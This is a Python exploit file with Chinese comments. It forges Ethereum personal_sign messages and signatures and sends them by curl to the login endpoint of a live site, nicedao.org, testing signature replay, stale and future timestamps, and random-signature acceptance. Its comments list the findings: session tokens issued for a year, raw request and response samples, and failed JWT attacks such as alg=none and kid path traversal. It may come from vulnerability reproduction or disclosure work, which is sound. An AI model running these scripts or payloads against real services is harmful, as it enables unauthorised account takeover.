#!/usr/bin/env python3
# ethsign.py —— 自包含 secp256k1 + EIP-191 personal_sign（只依赖 pycryptodome 的 keccak）
# 用途：给 /api/versig 造 message/signature，输出 address 便于和返回的 username 对齐
import secrets, sys, json, time, datetime
from Cryptodome.Hash import keccak

P  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8

def inv(a, m=P):
    return pow(a, m - 2, m)

def pt_add(p, q):
    if p is None: return q
    if q is None: return p
    if p[0] == q[0] and (p[1] + q[1]) % P == 0: return None
    if p == q:
        l = (3 * p[0] * p[0]) * inv(2 * p[1]) % P
    else:
        l = (q[1] - p[1]) * inv(q[0] - p[0]) % P
    x = (l * l - p[0] - q[0]) % P
    y = (l * (p[0] - x) - p[1]) % P
    return (x, y)

def pt_mul(k, p=(Gx, Gy)):
    r = None
    while k:
        if k & 1: r = pt_add(r, p)
        p = pt_add(p, p)
        k >>= 1
    return r

def keccak256(b):
    return bytes.fromhex(keccak.new(digest_bits=256, data=b).hexdigest())

def addr_from_pub(pub):
    return keccak256(pub[0].to_bytes(32, 'big') + pub[1].to_bytes(32, 'big'))[-20:]

def personal_hash(msg: bytes):
    return keccak256(b"\x19Ethereum Signed Message:\n" + str(len(msg)).encode() + msg)

def sign(msg: bytes, priv: int):
    z = int.from_bytes(personal_hash(msg), 'big')
    while True:
        k = secrets.randbelow(N - 1) + 1
        R = pt_mul(k)
        r = R[0] % N
        if r == 0: continue
        s = (inv(k, N) * (z + r * priv)) % N
        if s == 0: continue
        recid = (R[1] & 1) | (2 if R[0] >= N else 0)
        if s > N // 2:
            s = N - s
            recid ^= 1
        break
    for cand in range(4):          # 本地自校验，确保服务端 ecrecover 出来的地址可预测
        x = r + (cand >> 1) * N
        if x >= P: continue
        y2 = (pow(x, 3, P) + 7) % P
        y = pow(y2, (P + 1) // 4, P)
        if y * y % P != y2: continue
        if (y & 1) != (cand & 1): y = P - y
        Rp = (x, y)
        if pt_mul(N, Rp) is not None: continue
        Q = pt_add(pt_mul(s, Rp), pt_mul((-z) % N))
        Q = pt_mul(inv(r, N), Q)
        if addr_from_pub(Q) == addr_from_pub(pt_mul(priv)):
            v = cand
            break
    else:
        raise RuntimeError("recovery failed")
    return '0x' + (r.to_bytes(32, 'big') + s.to_bytes(32, 'big') + bytes([27 + v])).hex()

def make_message(dt):
    # 必须与前端原文逐字节一致（含开头换行与空行）
    return "\nWelcome to nicedao!\n\nSign this message to verify your wallet ownership.\n\n" + dt.strftime("%Y-%m-%d %H:%M:%S")

if __name__ == '__main__':
    tzname = sys.argv[1] if len(sys.argv) > 1 else 'utc'
    priv = secrets.randbelow(N - 1) + 1
    addr = '0x' + addr_from_pub(pt_mul(priv)).hex()
    now = time.time()
    if tzname == 'utc':
        dt = datetime.datetime.utcfromtimestamp(now)
    elif tzname == 'utc8':
        dt = datetime.datetime.utcfromtimestamp(now + 8 * 3600)
    else:
        dt = datetime.datetime.fromtimestamp(now)
    msg = make_message(dt)
    print(json.dumps({"tz": tzname, "dt": dt.strftime("%Y-%m-%d %H:%M:%S"),
                      "address": addr, "priv": hex(priv), "message": msg,
                      "signature": sign(msg.encode(), priv)}))


# ---------------------------------------------------------------- 复现矩阵
# V1 重放：原样重发已被接受过的 message+signature  → 每次 code=20 且 exp 不同（无 nonce）
# V2/V3/V4 时间窗：now-300s / -3600s / -86400s 重新签名 → 全部 code=20（+120s 未来时间也过）
# F2 随机签名：message 任意 + signature=0x<随机32B r><随机32B s>1b → code=20
#               返回 username = 本地 ecrecover(message, sig) 的地址，且该 Token 通过 /api/verifyToken
#
# 时间窗 + 重放测试脚本（与 ethsign.py 同目录运行）：
#   python3 versig_timewindow.py
#   —— 内部对 https://<TARGET>/api/versig 逐条 POST，结果写 versig_timewindow_results.json
import json, subprocess, urllib.parse, datetime, time, os, sys
sys.path.insert(0, '.')
import ethsign

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def post(label, data):
    fn = 'adv_req_%s.txt' % label.replace(' ', '_')
    open(fn, 'w').write(data)
    cmd = ["curl", "-sS", "-m", "25", "--noproxy", "*", "-A", UA,
           "-X", "POST", "https://nicedao.org/api/versig",
           "-H", "Content-Type: application/x-www-form-urlencoded; charset=UTF-8",
           "-H", "Origin: https://nicedao.org", "-H", "Referer: https://nicedao.org/",
           "--data-binary", "@" + os.path.abspath(fn),
           "-w", "\n@@HTTP %{http_code}"]
    r = subprocess.run(cmd, capture_output=True, text=True)
    out = (r.stdout or '').strip()
    print(f"\n### {label}\n{out[:500]}")
    return out

def build(dt, priv):
    msg = ethsign.make_message(dt)
    sig = ethsign.sign(msg.encode(), priv)
    return "message=" + urllib.parse.quote(msg, safe='') + "&signature=" + urllib.parse.quote(sig, safe='')

res = {}
res['V1 replay same msg/sig'] = post('V1_replay', open('req_utc.txt').read())   # 首次成功那包原样重放
time.sleep(1.5)

priv = ethsign.secrets.randbelow(ethsign.N - 1) + 1
now = time.time()
for label, delta in [('V2 ts=-300s', -300), ('V3 ts=-3600s', -3600),
                     ('V4 ts=-86400s', -86400), ('V5 ts=+120s', 120)]:
    dt = datetime.datetime.utcfromtimestamp(now + delta)
    res[label] = post(label.replace(' ', '_'), build(dt, priv))
    time.sleep(1.5)

json.dump(res, open('versig_timewindow_results.json', 'w'), indent=1, ensure_ascii=False)


# ---------------------------------------------------------------- 原始报文样例
# 请求（form-urlencoded，message 内换行已 URL 编码）：
# POST /api/versig HTTP/2
# Host: <TARGET>
# Content-Type: application/x-www-form-urlencoded; charset=UTF-8
# Origin: https://<TARGET>
#
# message=%0AWelcome%20to%20nicedao%21%0A%0ASign%20this%20message%20to%20verify%20your%20wallet%20ownership.%0A%0A2026-11-09%2022%3A53%3A26&signature=0xd288e1ec...251b
#
# 响应：
# HTTP/2 200
# {"code":20,"message":"OK","data":{"Token":"eyJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6IjY5NzE5OGVi...iLCJpc3MiOiJnb2NoYWluIiwiZXhwIjoxODI1ODAwODMwfQ..."}}
#   —— payload: {"username":"<ecrecover 地址>","iss":"gochain","exp":<now+365d>}，alg=HS256
#
# 会话有效性对照：
# GET /api/verifyToken  Authorization: Bearer <Token>
#   → 200 {"code":20,"message":"OK","data":"<同一地址>"}
#
# JWT 侧阴性对照（这些都打不通，别浪费轮次）：
#   alg=none / HS256·HS512 随机密钥 / kid=../../../../dev/null / jku / username·iss 篡改 → {"code":1005,"message":"TOKEN格式错误"}
#   exp 篡改为 1 → {"code":1003}（过期）